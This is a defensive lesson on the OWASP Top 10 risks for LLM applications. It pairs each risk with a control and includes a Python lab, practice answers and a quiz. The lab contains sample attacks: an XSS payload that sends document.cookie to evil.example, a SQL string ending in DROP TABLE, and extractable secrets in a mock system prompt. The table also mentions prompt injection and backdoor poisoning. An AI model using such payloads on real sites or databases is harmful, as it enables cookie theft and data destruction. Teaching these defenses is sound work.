---
track: aisec
title: "The OWASP Top 10 for LLM applications, in code"
short: LLM Top 10
sub: All ten risks with an example and a control, and four of them as code: output that becomes XSS or SQL, secrets that leak from a system prompt, a shared vector index that crosses tenants, and a budget against runaway use.
---

:::goals
- name the ten OWASP LLM risks (2025) with an example and a control each
- handle model output as untrusted input to the next system
- keep secrets and access rules out of prompts
- isolate tenants in RAG and limit consumption
:::

## 1. The ten

| ID | Risk | Example | Main control |
| --- | --- | --- | --- |
| LLM01 | Prompt injection | a document tells the bot to reveal data | [lesson 2](#aisec-2): structure, least privilege, confirmation |
| LLM02 | Sensitive information disclosure | the bot repeats another customer's data or training data | access control before retrieval, redaction, data minimisation |
| LLM03 | Supply chain | a tampered model file or a malicious plugin | trusted sources, signatures, scanning models and packages |
| LLM04 | Data and model poisoning | planted documents skew answers or plant a backdoor | provenance of training and RAG data, review, evaluation |
| LLM05 | Improper output handling | model output put into HTML, SQL or a shell | treat output as untrusted: escape, validate, parameterise |
| LLM06 | Excessive agency | an assistant that can delete when it only needs to read | minimal tools, minimal permissions, approvals |
| LLM07 | System prompt leakage | a discount code or API key in the prompt gets extracted | no secrets in prompts; enforce rules in code |
| LLM08 | Vector and embedding weaknesses | one shared index leaks across tenants; embeddings inverted | per-tenant filters from identity, access control on vectors ([lesson 9](#aisec-9)) |
| LLM09 | Misinformation | confident made-up facts, packages or citations | grounding, citations, checks, human review where it matters |
| LLM10 | Unbounded consumption | huge prompts or loops burn money or deny service | rate limits, token budgets, timeouts, size limits |

## 2. Four of them as code

```run
mkdir -p ~/lab/aisec && cd ~/lab/aisec
cat > llm_top10.py <<'EOF'
# Four entries of the OWASP Top 10 for LLM applications, each as a bug and its fix.
import html, re

print("LLM05 improper output handling: model output is untrusted input to whatever comes next")
model_reply = 'Here is your summary <img src=x onerror="fetch(\'//evil.example/?c=\'+document.cookie)">'
print("   unsafe page:", f"<div>{model_reply}</div>"[:70], "...")
print("   escaped    :", f"<div>{html.escape(model_reply)}</div>"[:70], "...")
generated_sql = "SELECT * FROM orders WHERE customer = 'asha'; DROP TABLE orders"
ok = re.fullmatch(r"SELECT [\w\s,*]+ FROM orders( WHERE \w+ = '[\w ]+')?", generated_sql.strip())
print("   model-written SQL:", generated_sql, "->", "run it on a READ-ONLY connection" if ok else "rejected: not a single read-only query")

print("\nLLM07 system prompt leakage: anything in the prompt can come out")
system_prompt = "You are ShopBot. Discount code for VIPs: VIP-50-OFF. Admin API key: sk-demo-123."
leak = re.findall(r"VIP-[\w-]+|sk-[\w-]+", system_prompt)
print("   secrets an attacker could extract by asking nicely:", leak, "-> keep secrets and rules in code, not in the prompt")

print("\nLLM08 vector and embedding weaknesses: one index, many tenants")
chunks = [("acme", "Acme pays suppliers on day 45."), ("globex", "Globex salary bands: L5 = 40 lakh."), ("acme", "Acme office opens at 9.")]
def search(q, tenant=None):
    hits = [t for org, t in chunks if (tenant is None or org == tenant) and any(w in t.lower() for w in q.lower().split())]
    return hits
print("   acme user asks 'salary bands' without a filter:", search("salary bands"))
print("   with tenant filter from the LOGIN (not from the prompt):", search("salary bands", tenant="acme"))

print("\nLLM10 unbounded consumption: a budget per user and per request")
class Budget:
    def __init__(self, tokens_per_day): self.left = tokens_per_day
    def spend(self, n):
        if n > 8000: return "rejected: request too large"
        if n > self.left: return "rejected: daily budget used up"
        self.left -= n; return f"ok ({self.left} left)"
b = Budget(20000)
print("  ", [b.spend(n) for n in (3000, 50000, 7000, 7000, 7000)])
EOF
python3 llm_top10.py
```

- **LLM05:** the model's "summary" contained an image tag with a script; rendered raw, it would steal cookies ([XSS](#secops-15)). Escape it. Model-written SQL must be validated and run on a **read-only** connection; better, let the model choose from parameterised queries you wrote.
- **LLM07:** anything in the system prompt can be talked out of the model. Keep secrets in code or a vault, and enforce rules (who gets a discount) in code that the model cannot argue with.
- **LLM08:** without a tenant filter, an Acme user's question retrieved Globex salary data. The filter must come from the **login**, never from the prompt (a user can type "I am Globex").
- **LLM10:** per-request and per-day budgets refused an oversized request and stopped the user once the day's tokens were used.

## 3. Using the list

Run through the ten during design reviews and before launch, add a test case for each risk that applies, and re-run them in CI as you change prompts and models ([evaluations](#aideep-20)). The list is a reminder, not a complete standard.

## Common misconceptions

- "The model filters harmful output, so we can render it directly." Output handling is the application's job.
- "A secret in the system prompt is safe because users cannot see the prompt." They can often get the model to repeat it.
- "Misinformation is a quality issue, not security." A made-up package name or a wrong policy answer becomes an attack path or a liability.

## Practice (answers below)

1. Add LLM06 to `llm_top10.py`: an assistant with tools `read_ticket`, `close_ticket`, `delete_customer`. Which would you remove for a summarising bot?
2. The model suggests `pip install fastjsonx`, which you have never heard of. Which risk is this and what do you do?
3. Why must the tenant filter come from the login and not from the prompt?

:::recap
- Ten LLM risks: **injection, disclosure, supply chain, poisoning, output handling, excessive agency, prompt leakage, vector weaknesses, misinformation, unbounded consumption**.
- Model output is **untrusted input** to whatever comes next.
- No secrets or rules in prompts; tenant filters from **identity**; **budgets** and limits.
:::

:::note Answers
1. Remove `close_ticket` and `delete_customer`; a summariser needs only `read_ticket`. 2. LLM09 misinformation leading to LLM03 supply chain risk (a hallucinated or squatted package). Check the package exists, its age, maintainers and downloads before installing; prefer known alternatives. 3. The prompt is user-controlled text; anyone could claim another tenant. Identity comes from authentication.
:::

```quiz
? Model output is inserted into a web page without escaping. Which risk?
+ LLM05 improper output handling
- LLM10 unbounded consumption
- LLM09 misinformation
- LLM03 supply chain
! It becomes XSS.

? Where should a VIP discount code live?
+ In application code or a secret store, enforced by code
- In the system prompt
- In the RAG index
- In the model's training data
! Prompts can be extracted.

? An agent has delete permissions it never needs. Which risk?
+ LLM06 excessive agency
- LLM07 system prompt leakage
- LLM08 vector weaknesses
- LLM01 prompt injection
! Give the fewest tools and permissions.
```
